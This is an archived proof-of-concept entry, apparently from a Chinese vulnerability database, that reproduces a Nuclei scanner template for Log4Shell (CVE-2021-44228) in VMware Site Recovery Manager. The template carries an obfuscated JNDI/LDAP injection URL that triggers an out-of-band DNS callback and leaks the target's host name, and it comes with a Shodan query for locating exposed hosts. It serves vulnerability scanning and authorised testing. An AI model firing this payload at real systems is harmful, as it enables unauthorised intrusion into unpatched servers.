---
title: 'vmware-siterecovery-log4j-rce: VMware Site Recovery Manager - Remote Code Execution (Apache Log4j)'
cve: ''
severity: 高危
type: ''
vendor: apache
product: vmware-siterecovery
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/vmware-siterecovery-log4j-rce.yaml
biupoc_url: https://poc.biu.life/ti/Me8Sr7GDE8f1-Nyeq8yrQKaYyKuWTaYabJc0hhytfBSSiree5PcfO-u9pa2-E9sOXSl9WFbgvCxtS9bBGTfH-aXGV3qbmyA5owiosc9ZdkscUenPPRDQoclkvym4dWgTWQDeLNr0yKe9VqAWrA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/vmware-siterecovery-log4j-rce.yaml
- https://s4e.io/tools/vmware-site-recovery-manager-remote-code-execution
- https://pentest-tools.com/vulnerabilities-exploits/vmware-site-recovery-manager-remote-code-execution-apache-log4j_22820
- https://knowledge.broadcom.com/external/article/317501/workaround-instructions-to-address-cve20.html
- https://www.vmware.com/security/advisories/VMSA-2021-0028.html
- https://horizon3.ai/attack-research/attack-blogs/the-long-tail-of-log4shell-exploitation/
- https://www.cybersecurity-help.cz/vdb/SB2021121328
---

# vmware-siterecovery-log4j-rce: VMware Site Recovery Manager - Remote Code Execution (Apache Log4j)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Me8Sr7GDE8f1-Nyeq8yrQKaYyKuWTaYabJc0hhytfBSSiree5PcfO-u9pa2-E9sOXSl9WFbgvCxtS9bBGTfH-aXGV3qbmyA5owiosc9ZdkscUenPPRDQoclkvym4dWgTWQDeLNr0yKe9VqAWrA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：vmware-siterecovery
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

VMware Site Recovery Manager is susceptible to remote code execution via the Apache Log4j framework. An attacker can execute malware, obtain sensitive information, modify data, and/or gain full control over a compromised system without entering necessary credentials.

## PoC

```yaml
id: vmware-siterecovery-log4j-rce

info:
  name: VMware Site Recovery Manager - Remote Code Execution (Apache Log4j)
  author: akincibor
  severity: critical
  description: |
    VMware Site Recovery Manager is susceptible to remote code execution via the Apache Log4j framework. An attacker can execute malware, obtain sensitive information, modify data, and/or gain full control over a compromised system without entering necessary credentials.
  reference:
    - https://www.horizon3.ai/the-long-tail-of-log4shell-exploitation/
    - https://logging.apache.org/log4j/2.x/security.html
    - https://nvd.nist.gov/vuln/detail/CVE-2021-44228
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cve-id: CVE-2021-44228
    cwe-id: CWE-77
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"VMware Site Recovery Manager"
  tags: cve,cve2021,jndi,log4j,rce,oast,vmware,siterecovery,kev,vuln
variables:
  rand1: '{{rand_int(111, 999)}}'
  rand2: '{{rand_int(111, 999)}}'

http:
  - method: GET
    path:
      - '{{BaseURL}}/dr/authentication/oauth2/oauth2login?error=$%7Bjndi%3Aldap%3A%2F%2F$%7B%3A-{{rand1}}%7D$%7B%3A-{{rand2}}%7D.$%7BhostName%7D.uri.{{interactsh-url}}%7D'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '<title>Error - Site Recovery</title>'

      - type: word
        part: interactsh_protocol # Confirms the DNS Interaction
        words:
          - "dns"

      - type: regex
        part: interactsh_request
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

    extractors:
      - type: kval
        kval:
          - interactsh_ip

      - type: regex
        part: interactsh_request
        group: 2
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

      - type: regex
        part: interactsh_request
        group: 1
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'
# digest: 4a0a00473045022100c9d44d2643887ecdf715ea41a6ab288406a16fb6be091a36fe9fa6e3c879cf1e022067a561888622be332857e27577d708b0ef60e9f07d57419250e1296d9d2648ed:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_vmware-siterecovery-log4j-rce-vmware-site-recovery-manager-remote-code-execution-apache-lo.yaml`](../../pocs/2025/2025_vmware-siterecovery-log4j-rce-vmware-site-recovery-manager-remote-code-execution-apache-lo.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/vmware-siterecovery-log4j-rce.yaml
- https://s4e.io/tools/vmware-site-recovery-manager-remote-code-execution
- https://pentest-tools.com/vulnerabilities-exploits/vmware-site-recovery-manager-remote-code-execution-apache-log4j_22820
- https://knowledge.broadcom.com/external/article/317501/workaround-instructions-to-address-cve20.html
- https://www.vmware.com/security/advisories/VMSA-2021-0028.html
- https://horizon3.ai/attack-research/attack-blogs/the-long-tail-of-log4shell-exploitation/
- https://www.cybersecurity-help.cz/vdb/SB2021121328
